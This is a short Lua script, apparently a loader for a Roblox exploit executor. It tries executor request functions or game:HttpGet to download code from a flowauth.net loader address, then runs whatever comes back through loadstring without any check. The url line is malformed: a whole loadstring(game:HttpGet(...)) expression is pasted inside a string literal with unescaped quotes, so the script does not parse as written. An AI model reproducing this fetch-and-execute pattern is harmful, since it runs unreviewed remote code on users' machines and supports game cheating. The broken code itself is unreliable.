local url = "loadstring(game:HttpGet("https://flowauth.net/v1/loaders/366f7b277bc500a734165295db2898c6.lua"))()" 

local req = request or http_request or (syn and syn.request)
local code

if req then
    local ok, res = pcall(req, { Url = url, Method = "GET" })
    if ok and type(res) == "table" then
        code = res.Body
    end
end

if not code then
    local ok, body = pcall(function() return game:HttpGet(url) end)
    if ok and type(body) == "string" then
        code = body
    end
end

if code then
    local fn = loadstring(code)
    if fn then
        pcall(fn)
    end
end
